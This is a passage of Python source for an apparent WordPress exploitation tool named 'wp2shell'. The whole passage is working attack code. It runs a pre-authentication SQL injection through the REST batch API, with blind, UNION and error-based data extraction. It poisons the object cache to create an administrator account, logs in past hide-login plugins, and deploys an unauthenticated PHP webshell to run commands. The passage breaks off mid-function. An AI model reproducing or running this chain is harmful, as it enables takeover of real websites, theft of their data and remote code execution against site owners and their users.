        self.primer: dict = dict(DESYNC_PRIMER)

    def blind_inject(self, condition: str, *, timeout: float = None) -> Response:
        """Boolean oracle: inject into WHERE clause, detect via response body."""
        sqli = f"0) AND ({condition})-- -"
        return self.client.batch(self._blind_payload(sqli),
                                 timeout=timeout or self.client.timeout)

    def union_inject(self, rows: str, *, timeout: float = None,
                     tail_requests: List[dict] = None) -> Response:
        """UNION injection via widgets cross-schema desync.

        per_page=500 → posts_per_page=500 → 500<500 is FALSE → split disabled.
        orderby=none → empty ORDER BY (avoids MySQL 8 table-qualified UNION error).
        Multi-line comment kills trailing WHERE/LIMIT across template newlines.
        """
        sql_term = "\n-- " * 6
        sqli = f"0) AND 1=0 UNION ALL {rows}{sql_term}"
        return self.client.batch(
            self._union_payload(sqli, tail_requests), timeout=timeout)

    def _primer(self) -> dict:
        return dict(self.primer)

    def _blind_payload(self, sqli: str) -> dict:
        encoded = urllib.parse.quote(sqli, safe="")
        # posts + author_exclude under desync → WP_Query boolean oracle.
        # (users collection often returns [] even when SQLi is live.)
        inner = {"requests": [
            self._primer(),
            {
                "method": "GET",
                "path": f"/wp/v2/posts?author_exclude={encoded}&per_page=1",
            },
            {"method": "GET", "path": "/wp/v2/categories"},
            {"method": "GET", "path": "/wp/v2/tags"},
        ]}
        return {"requests": [
            self._primer(),
            {"method": "POST", "path": "/wp/v2/posts", "body": inner},
            {"method": "POST", "path": "/batch/v1", "body": {"requests": []}},
        ]}

    def _union_payload(self, sqli: str,
                       tail_requests: List[dict] = None) -> dict:
        encoded = urllib.parse.quote(sqli, safe="")
        inner_requests = [
            self._primer(),
            {"method": "GET", "path": (
                f"/wp/v2/widgets?author_exclude={encoded}"
                "&per_page=500&orderby=none"
            )},
            {"method": "GET", "path": "/wp/v2/posts"},
            {"method": "GET", "path": "/wp/v2/categories"},
        ]
        if tail_requests:
            inner_requests.extend(tail_requests)
            # Second identical user create — helps flaky re-entry races.
            for tr in list(tail_requests):
                if tr.get("path") == "/wp/v2/users" and "body" in tr:
                    inner_requests.append(
                        {"method": "POST", "path": "/wp/v2/users", "body": tr["body"]}
                    )
                    break
            inner_requests.append(
                {"method": "POST", "path": "/wp/v2/users", "body": {}})
        return {"requests": [
            self._primer(),
            {"method": "POST", "path": "/wp/v2/posts",
             "body": {"requests": inner_requests}},
            {"method": "POST", "path": "/batch/v1", "body": {"requests": []}},
        ]}


# ═══════════════════════════════════════════════════════════════════════════════
# Extraction Engines
# ═══════════════════════════════════════════════════════════════════════════════

class BlindExtractor:
    """Boolean-blind binary search (works universally, ~7 requests/char)."""

    technique = "blind"

    def __init__(self, desync: Desync) -> None:
        self.desync = desync
        self.requests = 0

    def available(self) -> bool:
        return self._oracle("1=1") and not self._oracle("1=2")

    def confirm_timing(self, sleep: float = 3.0) -> Tuple[float, float]:
        """Return (baseline, delayed) elapsed times."""
        baseline = self._timed("1=1")
        delayed = self._timed(f"SLEEP({sleep})")
        return baseline, delayed

    def integer(self, query: str) -> int:
        val = self.extract(query, max_length=11)
        return int(val) if val.lstrip("-").isdigit() else 0

    def extract(self, query: str, *, max_length: int = 128,
                on_char: Callable[[str], None] = None) -> str:
        length = self._binary_search(
            f"LENGTH(({query}))", 0, max_length)
        chars: list = []
        for i in range(1, length + 1):
            c = self._binary_search(
                f"ORD(SUBSTR(({query}),{i},1))", 32, 126)
            chars.append(chr(c))
            if on_char:
                on_char("".join(chars))
        return "".join(chars)

    def _oracle(self, condition: str) -> bool:
        resp = self.desync.blind_inject(condition)
        self.requests += 1
        return self._oracle_from_response(resp)

    @staticmethod
    def _oracle_from_response(resp: Response) -> bool:
        """True if nested posts collection indicates SQL match.

        Prefer X-WP-Total (forged leftovers can empty body while total>0).
        Fall back to non-empty JSON list body.
        """
        try:
            data = resp.json()
            nested = data["responses"][1]["body"]["responses"][1]
        except (json.JSONDecodeError, KeyError, IndexError, TypeError,
                AttributeError, ValueError):
            return False

        if not isinstance(nested, dict):
            return False

        headers = nested.get("headers") or {}
        if isinstance(headers, dict):
            for key in ("X-WP-Total", "x-wp-total"):
                total = headers.get(key)
                if total is not None:
                    try:
                        return int(total) > 0
                    except (TypeError, ValueError):
                        pass

        body = nested.get("body")
        return isinstance(body, list) and len(body) > 0

    def _timed(self, condition: str) -> float:
        resp = self.desync.blind_inject(condition, timeout=60)
        self.requests += 1
        return resp.elapsed

    def _binary_search(self, expr: str, low: int, high: int) -> int:
        while low < high:
            mid = (low + high) // 2
            if self._oracle(f"{expr}>{mid}"):
                low = mid + 1
            else:
                high = mid
        return low


class UnionExtractor:
    """In-band UNION extraction (1 request per value, fastest).

    Forges a fake WP_Post whose post_title contains the hex-encoded query
    result. The response includes the rendered post with our data.
    """

    technique = "union"

    def __init__(self, desync: Desync) -> None:
        self.desync = desync
        self.requests = 0

    def available(self) -> bool:
        result = self.extract("SELECT 'wp2shell_probe'")
        return result == "wp2shell_probe"

    def integer(self, query: str) -> int:
        val = self.extract(query)
        return int(val) if val and val.lstrip("-").isdigit() else 0

    def extract(self, query: str, *, max_length: int = 4096,
                on_char: Callable[[str], None] = None) -> Optional[str]:
        title_expr = f"CONCAT(0x{UNION_MARKER_HEX},HEX(CAST(({query}) AS CHAR)))"
        row = self._forge_row(title=title_expr)
        resp = self.desync.union_inject(row)
        self.requests += 1
        return self._decode_response(resp)

    def _forge_row(self, *, title: str = "''") -> str:
        return "SELECT " + ",".join([
            "99999999",
            "1",
            f"'{POST_DATE}'",
            f"'{POST_DATE}'",
            "''",
            title,
            "''",
            "'publish'",
            "'closed'",
            "'closed'",
            "''",
            sql_hex(f"u{secrets.token_hex(4)}"),
            "''",
            "''",
            f"'{POST_DATE}'",
            f"'{POST_DATE}'",
            "''",
            "0",
            "''",
            "0",
            "'post'",
            "''",
            "0",
        ])

    def _decode_response(self, resp: Response) -> Optional[str]:
        marker = bytes.fromhex(UNION_MARKER_HEX).decode()
        idx = resp.body.find(marker)
        if idx < 0:
            return None
        after = resp.body[idx + len(marker):]
        hex_chars: list = []
        for ch in after:
            if ch in "0123456789abcdefABCDEF":
                hex_chars.append(ch)
            else:
                break
        if not hex_chars:
            return ""
        try:
            return bytes.fromhex("".join(hex_chars)).decode("utf-8", "replace")
        except ValueError:
            return None


class ErrorExtractor:
    """Error-based extraction via EXTRACTVALUE (~30 chars/request)."""

    technique = "error"

    def __init__(self, desync: Desync) -> None:
        self.desync = desync
        self.requests = 0

    def available(self) -> bool:
        resp = self.desync.blind_inject(
            "EXTRACTVALUE(1,CONCAT(0x7e,'wp2sprobe'))")
        self.requests += 1
        return "wp2sprobe" in resp.body

    def integer(self, query: str) -> int:
        val = self.extract(query)
        return int(val) if val and val.lstrip("-").isdigit() else 0

    def extract(self, query: str, *, max_length: int = 128,
                on_char: Callable[[str], None] = None) -> Optional[str]:
        if max_length <= 30:
            return self._chunk(query, 1, max_length)
        result = ""
        offset = 1
        while len(result) < max_length:
            chunk = self._chunk(query, offset, 30)
            if not chunk:
                break
            result += chunk
            offset += len(chunk)
            if on_char:
                on_char(result)
            if len(chunk) < 30:
                break
        return result

    def _chunk(self, query: str, offset: int, length: int) -> Optional[str]:
        condition = (
            f"EXTRACTVALUE(1,CONCAT(0x7e,"
            f"SUBSTR(({query}),{offset},{length})))"
        )
        resp = self.desync.blind_inject(condition)
        self.requests += 1
        match = re.search(r"~([^'\"<]*)", resp.body)
        return match.group(1) if match else None


def select_extractor(desync: Desync) -> Optional[Any]:
    """Auto-detect the fastest available extraction technique."""
    union = UnionExtractor(desync)
    if union.available():
        good("UNION extraction available (in-band, 1 request/value)")
        return union

    error = ErrorExtractor(desync)
    if error.available():
        good("Error-based extraction available (~30 chars/request)")
        return error

    blind = BlindExtractor(desync)
    if blind.available():
        info("Blind extraction available (binary search, ~7 req/char)")
        return blind

    return None


# ═══════════════════════════════════════════════════════════════════════════════
# Reconnaissance
# ═══════════════════════════════════════════════════════════════════════════════

def find_embed_url(client: Client) -> Optional[str]:
    """Locate a published post URL for oEmbed local shortcircuit."""
    try:
        resp = client.get("/?rest_route=/wp/v2/posts&per_page=1&_fields=link")
        if resp.status == 200:
            posts = resp.json()
            if posts and isinstance(posts, list):
                return posts[0]["link"]
    except (json.JSONDecodeError, KeyError, IndexError, TypeError):
        pass

    try:
        resp = client.get("/")
        if resp.status == 200:
            m = re.search(
                r'<link\s+rel=["\']canonical["\']\s+href=["\']([^"\']+)',
                resp.body)
            if m:
                return m.group(1)
    except TargetError:
        pass

    return f"{client.base_url}/?p=1"


def detect_version(client: Client) -> Optional[str]:
    """Attempt to read WordPress version from generator meta or feeds."""
    try:
        resp = client.get("/")
        m = re.search(
            r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']WordPress\s+([\d.]+)',
            resp.body)
        if m:
            return m.group(1)
    except TargetError:
        pass
    return None


def discover_prefix(extractor, default: str = "wp_") -> str:
    """Discover table prefix via INFORMATION_SCHEMA."""
    try:
        result = extractor.extract(
            "SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES "
            "WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME LIKE '%usermeta' "
            "ORDER BY TABLE_NAME LIMIT 1",
            max_length=64)
        if result and result.endswith("usermeta"):
            return result[:-8]
    except Exception:
        pass
    return default


def discover_admin_id(extractor, prefix: str) -> int:
    """Find the first administrator's user ID."""
    try:
        result = extractor.integer(
            f"SELECT u.ID FROM {prefix}users u "
            f"INNER JOIN {prefix}usermeta m ON u.ID=m.user_id "
            f"WHERE m.meta_key='{prefix}capabilities' "
            f"AND m.meta_value LIKE '%administrator%' "
            f"ORDER BY u.ID LIMIT 1")
        if result > 0:
            return result
    except Exception:
        pass
    return 1


# ═══════════════════════════════════════════════════════════════════════════════
# Exploitation Chain
# ═══════════════════════════════════════════════════════════════════════════════

@dataclass
class PoisonGraph:
    """Defines the hierarchy loop structure for cache poisoning.

    Two independent parent-loops serve distinct purposes in the chain:

    Loop 1 (changeset_id <-> outer_id):
      Detected during oEmbed fallthrough's wp_update_post on oembed_id.
      Walk: oembed_id → changeset (override) → outer → changeset → LOOP.
      Fix-up calls wp_update_post(changeset_id) which reads poisoned cache
      (type=customize_changeset, status=future, date=past) and writes it
      to the real DB. Future+past auto-converts to 'publish', firing
      _wp_customize_publish_changeset → wp_set_current_user(admin).

    Loop 2 (reentry_id <-> inner_id):
      Detected during nav_menu_item UPDATE path's wp_update_post on
      navitem_id. The setting uses a positive post_id (real DB post
      poisoned as type=nav_menu_item), entering the UPDATE path at
      nav-menu.php:614. object_id=inner_id → get_post(inner_id)->
      post_parent=reentry_id → $original_parent=reentry_id. Walk:
      navitem_id → reentry (override) → inner → reentry → LOOP.
      Fix-up calls wp_update_post(reentry_id), writing cached
      type=request+status=parse to DB. Transition fires
      do_action("parse_request") → rest_api_loaded → serve_request
      re-enters the batch with admin context.
    """
    cache_post_ids: List[int]
    admin_id: int

    def __post_init__(self) -> None:
        base = FAKE_ID_BASE + secrets.randbelow(100_000_000)
        self.outer_id = base
        self.inner_id = base + 1
        self.changeset_id = self.cache_post_ids[0]
        self.oembed_id = self.cache_post_ids[1]
        self.navitem_id = self.cache_post_ids[2]
        self.reentry_id = self.cache_post_ids[3]

    def build_rows(self, changeset_json: str, embed_url: str) -> str:
        """Build the 7 UNION rows for the complete cache poisoning payload."""
        oembed_id_expr = (
            f"IF((@_wp2s:=IFNULL(@_wp2s,0)+1)=1,"
            f"{self.oembed_id},2000000000)"
        )

        embed_content = (
            f'[embed width="{EMBED_WIDTH}" height="{EMBED_HEIGHT}"]'
            f'{embed_url}'
            f'[/embed]'
        )

        rows = [
            # Trigger: embed shortcode in content, rendered by the_content
            sql_post_row(0, content=embed_content, title="trigger",
                         slug="trigger"),

            # Changeset: future+past → auto-publish → privilege escalation
            sql_post_row(self.changeset_id, content=changeset_json,
                         title="changeset", status="future",
                         slug=str(uuid.uuid4()),
                         parent=self.outer_id,
                         post_type="customize_changeset"),

            # Outer loop partner: parent=changeset creates Loop 1
            sql_post_row(self.outer_id, title="outer", status="draft",
                         slug="outer", parent=self.changeset_id),

            # oEmbed target: empty content → cache fallthrough → wp_update_post
            # Dynamic ID prevents re-poisoning on re-entry (@_wp2s=2 → 2B)
            sql_post_row(oembed_id_expr, title="oembed", slug="oembed",
                         parent=self.changeset_id),

            # Nav menu item: poisoned as type=nav_menu_item so
            # is_nav_menu_item() passes → enters UPDATE path
            sql_post_row(self.navitem_id, title="navitem", slug="navitem",
                         post_type="nav_menu_item"),

            # Re-entry post: type=request+status=parse → "parse_request" hook
            sql_post_row(self.reentry_id, title="reentry", status="parse",
                         slug="reentry", parent=self.inner_id,
                         post_type="request"),

            # Inner loop partner: parent=reentry creates Loop 2;
            # also serves as object_id target (post_parent=reentry read
            # at nav-menu.php:506 to set $original_parent)
            sql_post_row(self.inner_id, title="inner", status="draft",
                         slug="inner", parent=self.reentry_id),
        ]
        return " UNION ALL ".join(rows)


def build_changeset(graph: PoisonGraph) -> str:
    """Construct the changeset JSON stored in the poisoned post_content.

    Uses nav_menu_item[navitem_id] (positive/real post ID):
      - Positive ID → $is_placeholder=false → $menu_item_db_id=navitem_id
      - is_nav_menu_item(navitem_id) reads get_post_type from poisoned
        cache → 'nav_menu_item' → check passes (nav-menu.php:426)
      - Enters UPDATE path → nav-menu.php:614 calls wp_update_post
      - type=post_type → nav-menu.php:502-506 reads get_post(object_id)
      - object_id=inner_id (cached with post_parent=reentry_id)
      - $original_parent = reentry_id → post_parent set to reentry_id
      - wp_update_post fires hierarchy check with non-zero $post_id
      - Walk detects Loop 2 (reentry ↔ inner), fix-up writes reentry
        to DB → wp_transition_post_status → parse_request → re-entry
    """
    setting_key = f"nav_menu_item[{graph.navitem_id}]"
    data = {
        setting_key: {
            "value": {
                "object_id": graph.inner_id,
                "object": "post",
                "menu_item_parent": 0,
                "position": 1,
                "type": "post_type",
                "title": "",
                "url": "",
                "description": "",
                "attr_title": "",
                "target": "",
                "classes": "",
                "xfn": "",
                "status": "publish",
                "nav_menu_term_id": 0,
                "_invalid": False,
            },
            "type": "nav_menu_item",
            "user_id": graph.admin_id,
        }
    }
    return json.dumps(data, separators=(",", ":"))


class Exploiter:
    """Orchestrates the full pre-auth RCE chain."""

    def __init__(self, client: Client, *, prefix: str = "wp_") -> None:
        self.client = client
        self.desync = Desync(client)
        self.prefix = prefix

    def seed_oembed(self, embed_url: str, token: str) -> bool:
        """Create 4 oembed_cache posts via UNION-triggered embed rendering.

        Injects a fake post (ID=0) with [embed] shortcodes. When the posts
        controller renders it via the_content, WP resolves the embeds locally
        and creates oembed_cache posts in the database.
        """
        urls = [f"{embed_url}#{token}{i}" for i in range(4)]
        content = "".join(
            f'[embed width="{EMBED_WIDTH}" height="{EMBED_HEIGHT}"]'
            f'{u}[/embed]'
            for u in urls
        )
        row = sql_post_row(0, content=content, title="seed", slug="seed")
        debug(f"Seeding oEmbed with URL base: {embed_url}")
        resp = self.desync.union_inject(row)
        return resp.status in (200, 207, 400, 404)

    def extract_cache_ids(self, embed_url: str, token: str,
                          extractor) -> Optional[List[int]]:
        """Extract the 4 oembed_cache post IDs needed for the poison graph."""
        ids: list = []
        for i in range(4):
            url = f"{embed_url}#{token}{i}"
            key = oembed_cache_key(url)
            expr = (
                f"SELECT ID FROM {self.prefix}posts "
                f"WHERE post_type='oembed_cache' AND post_name='{key}' LIMIT 1"
            )
            pid = extractor.integer(expr)
            if pid == 0:
                return None
            ids.append(pid)
            progress(f"cache_post_ids[{i}] = {pid}")
        clear_progress()
        return ids

    def escalate(self, cache_post_ids: List[int], embed_url: str,
                 token: str, admin_id: int,
                 username: str, password: str, email: str) -> bool:
        """Fire the complete escalation chain.

        Returns True if administrator user exists after the chain.
        Prefers cookie login proof; falls back to SQLi DB proof when
        wp-login is broken (SSL redirect loop etc.).
        Sets self.login_ok / self.user_created for callers.
        """
        self.login_ok = False
        self.user_created = False
        graph = PoisonGraph(cache_post_ids, admin_id)
        changeset_json = build_changeset(graph)
        trigger_url = f"{embed_url}#{token}1"
        union_rows = graph.build_rows(changeset_json, trigger_url)

        user_body = {
            "username": username,
            "password": password,
            "email": email,
            "roles": ["administrator"],
        }

        debug(f"Poison graph: changeset={graph.changeset_id}, "
              f"oembed={graph.oembed_id}, navitem={graph.navitem_id}, "
              f"reentry={graph.reentry_id}")
        debug(f"Fake IDs: outer={graph.outer_id}, inner={graph.inner_id}")

        resp = self.desync.union_inject(
            union_rows,
            tail_requests=[
                {"method": "POST", "path": "/wp/v2/users", "body": user_body},
            ],
            timeout=self.client.timeout * 2,
        )

        created_hint = self._check_creation_response(resp)
        if created_hint:
            debug("batch reported user create HTTP 201")
            self.user_created = True

        # Fast path: REST PE user create uses bcrypt; verify login, else DB proof.
        # No stacked multi_query (INSERT/UPDATE) — rare on hosts, only wastes time.
        time.sleep(0.35)
        if self._verify_login(username, password):
            self.login_ok = True
            self.user_created = True
            return True
        time.sleep(0.45)
        if self._verify_login(username, password):
            self.login_ok = True
            self.user_created = True
            return True

        # DB proof: REST 201 can desync; login UI can be broken (302 loop / WAF).
        if self._verify_admin_user_db(username):
            self.user_created = True
            debug(
                "admin user present in DB but cookie login failed "
                "(wp-login loop / WAF / SSL) — escalate=partial OK"
            )
            return True

        if created_hint:
            # 201 seen but not yet visible in UNION — brief wait + recheck
            time.sleep(0.5)
            if self._verify_admin_user_db(username):
                self.user_created = True
                return True
            if self._verify_login(username, password):
                self.login_ok = True
                self.user_created = True
                return True

        return False

    def _check_creation_response(self, resp: Response) -> bool:
        """Look for HTTP 201 anywhere in nested batch response."""
        try:
            if re.search(r'"status"\s*:\s*201\b', resp.body or ""):
                return True
            data = resp.json()
            inner = data.get("responses", [{}])[1].get("body", {})
            for r in inner.get("responses", []):
                if isinstance(r, dict) and r.get("status") == 201:
                    return True
        except (json.JSONDecodeError, KeyError, IndexError, TypeError,
                AttributeError):
            pass
        return False

    def _verify_admin_user_db(self, username: str) -> bool:
        """True if username exists with administrator capability (via SQLi)."""
        try:
            ex = select_extractor(self.desync)
            if ex is None:
                return False
            u = username.replace("\\", "\\\\").replace("'", "''")
            login = ex.extract(
                f"SELECT user_login FROM {self.prefix}users "
                f"WHERE user_login='{u}' LIMIT 1",
                max_length=60,
            )
            if not login or login != username:
                return False
            caps = ex.extract(
                f"SELECT m.meta_value FROM {self.prefix}usermeta m "
                f"INNER JOIN {self.prefix}users u ON u.ID=m.user_id "
                f"WHERE u.user_login='{u}' "
                f"AND m.meta_key='{self.prefix}capabilities' LIMIT 1",
                max_length=120,
            ) or ""
            return "administrator" in caps
        except Exception as exc:
            debug(f"admin user db check: {exc}")
            return False

    def _verify_login(self, username: str, password: str) -> bool:
        """Confirm user creation by strict cookie login (incl. hide-login)."""
        session = AdminSession(self.client.base_url,
                               timeout=min(self.client.timeout, 25.0))
        ok = session.login_with_sqli_hints(
            username,
            password,
            sqli_client=self.client,
            table_prefix=self.prefix,
        )
        if not ok:
            return False
        return any(
            c.name.startswith("wordpress_logged_in") for c in session._jar
        )


# ═══════════════════════════════════════════════════════════════════════════════
# Post-Exploitation
# ═══════════════════════════════════════════════════════════════════════════════

class AdminSession:
    """Authenticated WordPress admin session with webshell capabilities.

    Deploy path: plugin zip upload → verify → theme-editor.php prepend fallback.
    Shell has no auth hash: ?c=cmd and ?up uploader (success:<filename>).
    """

    def __init__(self, base_url: str, *, timeout: float = 30.0,
                 proxy: Optional[str] = None) -> None:
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout
        self.proxy = proxy
        self._slug: Optional[str] = None
        self._shell_file: Optional[str] = None
        self._deploy_method: Optional[str] = None  # "plugin" | "theme" | ...
        self._username: Optional[str] = None
        self._password: Optional[str] = None
        self._login_path: Optional[str] = None
        self._deploy_deadline: float = 0.0
        self._jar = http.cookiejar.CookieJar()
        handlers = [
            urllib.request.HTTPCookieProcessor(self._jar),
            urllib.request.HTTPRedirectHandler(),
        ]
        if proxy:
            handlers.append(urllib.request.ProxyHandler(
                {"http": proxy, "https": proxy}))
        else:
            handlers.append(urllib.request.ProxyHandler({}))
        # TLS optional / self-signed labs
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            handlers.append(urllib.request.HTTPSHandler(context=ctx))
        except Exception:
            pass
        self._opener = urllib.request.build_opener(*handlers)
        self._opener.addheaders = [
            ("User-Agent",
             "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
             "AppleWebKit/537.36 (KHTML, like Gecko) "
             "Chrome/120.0.0.0 Safari/537.36"),
        ]

    def login(
        self,
        username: str,
        password: str,
        *,
        login_path: Optional[str] = None,
        extra_paths: Optional[List[str]] = None,
    ) -> bool:
        """POST credentials to wp-login or a custom path (wps-hide-login)."""
        self._username = username
        self._password = password
        paths: list[str] = []

        def _norm(p: str) -> str:
            p = p if p.startswith("/") else f"/{p}"
            if not p.endswith(".php") and not p.endswith("/"):
                p += "/"
            return p

        if login_path:
            paths.append(_norm(login_path))
        if extra_paths:
            for ep in extra_paths:
                np = _norm(ep)
                if np not in paths:
                    paths.append(np)
        for extra in (
            # AIOS / WAF often 403's bare wp-login.php but allows trailing slash
            "/wp-login.php/",
            "/wp-login.php/.",
            "/wp-login.php/index.php",
            "/wp-login.php",
            "/yonetimgiris/",
            "/login/",
            "/giris/",
            "/giris-yap/",
            "/uye-girisi/",
            "/user-login/",
            "/admin-login/",
            "/panel/",
            "/wp-admin/",  # sometimes redirect-to-login with form
        ):
            if extra not in paths:
                paths.append(extra)

        for path in paths:
            self._jar.clear()
            try:
                page = self._get(path)
            except Exception:
                continue
            low = page.lower()
            # Maintenance / hard block pages
            if "briefly unavailable for scheduled maintenance" in low:
                debug(f"login path {path}: maintenance mode")
                continue
            if "403 forbidden" in low and len(page) < 800:
                debug(f"login path {path}: 403 forbidden")
                continue
            has_form = (
                "loginform" in low
                or 'name="log"' in low
                or "user_login" in low
                or 'name="pwd"' in low
            )
            # Hidden-login SQLi slug: always POST even if form scrape failed
            force_post = bool(login_path and path.rstrip("/") == _norm(login_path).rstrip("/"))
            if not has_form and not force_post and path not in ("/wp-login.php",):
                continue
            self._post(path, {
                "log": username,
                "pwd": password,
                "wp-submit": "Log In",
                "redirect_to": f"{self.base_url}/wp-admin/",
                "testcookie": "1",
            })
            if any(c.name.startswith("wordpress_logged_in") for c in self._jar):
                self._login_path = path
                return True
            # Cookie sometimes set on redirect hop to admin/home
            self._get("/wp-admin/")
            if any(c.name.startswith("wordpress_logged_in") for c in self._jar):
                self._login_path = path
                return True
            self._get("/")
            if any(c.name.startswith("wordpress_logged_in") for c in self._jar):
                self._login_path = path
                return True
        return False

    def login_with_sqli_hints(
        self,
        username: str,
        password: str,
        *,
        sqli_client: Optional["Client"] = None,
        table_prefix: str = "wp_",
    ) -> bool:
        """Prefer SQLi-discovered hide-login slug, then standard login paths."""
        slugs: list[str] = []
        if sqli_client is not None:
            slugs = self._sqli_hidden_login_slugs(sqli_client, table_prefix)
            for slug in slugs:
                path = "/" + slug.strip("/") + "/"
                debug(f"trying hidden login path first: {path}")
                if self.login(username, password, login_path=path):
                    return True
        # Standard + common fallbacks
        if self.login(username, password, extra_paths=[
            f"/{s.strip('/')}/" for s in slugs
        ]):
            return True
        return False

    @staticmethod
    def _sqli_hidden_login_slugs(
        client: "Client", prefix: str
    ) -> List[str]:
        """Collect custom login slugs from common hide-login plugin options."""
        found: list[str] = []
        try:
            desync = Desync(client)
            ex = select_extractor(desync)
            if ex is None:
                return found
            # Direct option names used by popular plugins
            opt_names = (
                "whl_page",              # WPS Hide Login
                "rwl_page",              # Rename wp-login.php
                "hmwp_login_url",        # Hide My WP
                "hmwp_log_url",
                "wll_page",
                "login_customizer_settings",  # may be serialized
                "wdm_login_slug",
            )
            for opt in opt_names:
                try:
                    val = ex.extract(
                        f"SELECT option_value FROM {prefix}options "
                        f"WHERE option_name='{opt}' LIMIT 1",
                        max_length=120,
                    )
                except Exception:
                    continue
                if not val or val in ("wp2shell_probe",):
                    continue
                # plain slug
                if re.match(r"^[A-Za-z0-9_-]{2,64}$", val):
                    if val not in found:
                        found.append(val)
                    continue
                # serialized / json-ish: pull slug-like tokens
                for m in re.findall(r"[A-Za-z0-9_-]{3,40}", val):
                    if m.lower() in (
                        "s", "i", "a", "page", "login", "url", "http", "https",
                        "www", "php", "wp", "admin",
                    ):
                        continue
                    if m not in found and not m.isdigit():
                        found.append(m)
            # option names matching hide/login patterns
            for like in ("%whl%", "%hide%login%", "%wps_hide%"):
                try:
                    on = ex.extract(
                        f"SELECT option_name FROM {prefix}options "
                        f"WHERE option_name LIKE '{like}' LIMIT 1",
                        max_length=40,
                    )
                    if on and on not in ("wp2shell_probe",) and on not in opt_names:
                        val = ex.extract(
                            f"SELECT option_value FROM {prefix}options "
                            f"WHERE option_name='{on}' LIMIT 1",
                            max_length=80,
                        )
                        if val and re.match(r"^[A-Za-z0-9_-]{2,64}$", val):
                            if val not in found:
                                found.append(val)
                except Exception:
                    pass
        except Exception as exc:
            debug(f"hidden login slugs: {exc}")
        return found[:12]

    def is_authenticated(self) -> bool:
        if any(c.name.startswith("wordpress_logged_in") for c in self._jar):
            return True
        return False

    def deploy_webshell(
        self,
        *,
        sqli_client: Optional["Client"] = None,
        table_prefix: str = "wp_",
    ) -> Optional[str]:
        """Drop a PHP webshell; SUCCESS only when ?up shows the upload form.

        Budget: DEPLOY_BUDGET_SEC (default 35s). No image polyglots, no jpg/png
        uploads — only paths that execute PHP. Surfaces are probed first; dead
        UI is skipped instantly.
        """
        t0 = time.monotonic()
        self._deploy_deadline = t0 + DEPLOY_BUDGET_SEC

        def budget_left() -> float:
            return self._deploy_deadline - time.monotonic()

        def accept(path: Optional[str], name: str) -> Optional[str]:
            if not path:
                return None
            # Hard success criterion: ?up uploader form (PHP executed).
            if self.has_uploader(path):
                self._deploy_method = name
                debug(
                    f"deploy OK via {name} in "
                    f"{time.monotonic() - t0:.1f}s → {path}"
                )
                return path
            debug(f"{name}: path {path} has no ?up (not counting)")
            return None

        # Auth deploy only (theme/plugin zip, editors, xmlrpc, code-snippets).
        # No stacked multi_query gates/DUMPFILE — almost never works, burns budget.
        surfaces = self._probe_deploy_surfaces()
        debug(f"deploy surfaces: {surfaces} budget={budget_left():.1f}s")

        plan: list[tuple[str, Callable[[], Optional[str]], bool]] = [
            ("theme-zip", self._deploy_via_theme_zip, surfaces.get("themezip", False)),
            ("plugin", self._deploy_via_plugin, surfaces.get("pluginzip", False)),
            (
                "theme-editor",
                self._deploy_via_theme_editor,
                surfaces.get("theme_editor", False),
            ),
            (
                "plugin-editor",
                self._deploy_via_plugin_editor,
                surfaces.get("plugin_editor", False),
            ),
            ("media-php", self._deploy_via_media_php, surfaces.get("media", False)),
            (
                "xmlrpc-php",
                self._deploy_via_xmlrpc,
                bool(self._username and self._password),
            ),
            # When /wp-admin is 403 but front-end cookie+REST works (AIOS etc.)
            ("code-snippets", self._deploy_via_code_snippets, True),
        ]
        for name, fn, available in plan:
            if budget_left() < 3.0:
                debug(f"deploy budget exhausted before {name}")
                break
            if not available:
                debug(f"skip {name} (surface unavailable)")
                continue
            try:
                path = fn()
            except Exception as exc:
                debug(f"{name} deploy exception: {exc}")
                path = None
            got = accept(path, name)
            if got:
                return got
            debug(f"{name} failed ({budget_left():.1f}s left)")

        debug(f"deploy failed total {time.monotonic() - t0:.1f}s")
        return None

    def _probe_deploy_surfaces(self) -> Dict[str, bool]:
        """Fast map: which PHP drop UIs exist for this session."""
        out: Dict[str, bool] = {
            "pluginzip": False,
            "themezip": False,
            "plugin_editor": False,
            "theme_editor": False,
            "media": False,
            "dashboard": False,
        }
        checks = (
            ("pluginzip", "/wp-admin/plugin-install.php?tab=upload",
             ("pluginzip", 'name="pluginzip"')),
            ("themezip", "/wp-admin/theme-install.php?tab=upload",
             ("themezip", 'name="themezip"')),
            ("plugin_editor", "/wp-admin/plugin-editor.php",
             ("newcontent", "plugin-editor")),
            ("theme_editor", "/wp-admin/theme-editor.php",
             ("newcontent", "theme-editor")),
            ("media", "/wp-admin/media-new.php",
             ("async-upload", "html-upload", "media-new")),
            ("dashboard", "/wp-admin/",
             ("wpadminbar", "Dashboard", "index.php")),
        )
        for key, path, needles in checks:
            if getattr(self, "_deploy_deadline", 0) and (
                self._deploy_deadline - time.monotonic() < 2
            ):
                break
            try:
                html = self._get(path)
            except Exception:
                continue
            low = html.lower()
            # Login / 2FA trap pages are not usable surfaces
            if "log in" in low[:400] and "wpadminbar" not in low:
                continue
            if any(n.lower() in low for n in needles):
                # Prefer strong markers for zip forms
                if key in ("pluginzip", "themezip"):
                    out[key] = needles[0] in low or needles[1] in low
                elif key in ("plugin_editor", "theme_editor"):
                    out[key] = "newcontent" in low
                else:
                    out[key] = True
        return out

    def _deploy_req_timeout(self) -> float:
        left = getattr(self, "_deploy_deadline", 0) - time.monotonic()
        if left <= 0:
            return 3.0
        return max(3.0, min(DEPLOY_REQ_TIMEOUT, left - 0.5))

    @staticmethod
    def _shell_query_url(base: str, shell_path: str, query: str) -> str:
        """Build shell URL; path '/' means site-root snippet shell."""
        sp = shell_path if shell_path not in ("", None) else "/"
        if not sp.startswith("/"):
            sp = "/" + sp
        if sp == "/":
            return f"{base.rstrip('/')}/?{query}"
        return f"{base.rstrip('/')}{sp}?{query}"

    def run(self, shell_path: str, command: str) -> Optional[str]:
        """Execute a command via the webshell (?c=) — no token/hash."""
        params = urllib.parse.urlencode({"c": command})
        url = self._shell_query_url(self.base_url, shell_path, params)
        try:
            resp = self._opener.open(
                urllib.request.Request(url), timeout=self.timeout)
            output = resp.read().decode("utf-8", "replace")
            m = re.search(rf"{MARKER}::(.*?)::END", output, re.S)
            return m.group(1) if m else None
